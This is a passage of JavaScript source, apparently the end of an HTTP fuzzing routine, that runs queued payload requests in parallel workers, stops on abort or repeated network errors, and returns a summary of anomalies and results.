        try {
          await runOne(queue[index]);
        } catch (error) {
          debug('payload request crashed', error?.message || String(error));
          halt = 'too-many-errors';
          truncated = true;
          return;
        }
        if (halt) return;
      }
    });

    await Promise.all(workers);

    if (halt === 'aborted' || (signal && signal.aborted)) {
      return runtimeFailure('aborted', `aborted after ${requestsMade} request(s)`);
    }

    const response = {
      ok: true,
      baseUrl: plan.baseUrl,
      summary: finalSummary(),
      anomalies,
      results,
    };
    if (halt === 'too-many-errors') {
      response.error = 'too-many-errors';
      response.detail = `stopped after ${CONSECUTIVE_ERROR_LIMIT} consecutive network errors`;
    }
    return response;
  }

  return { catalog, fuzz };
}
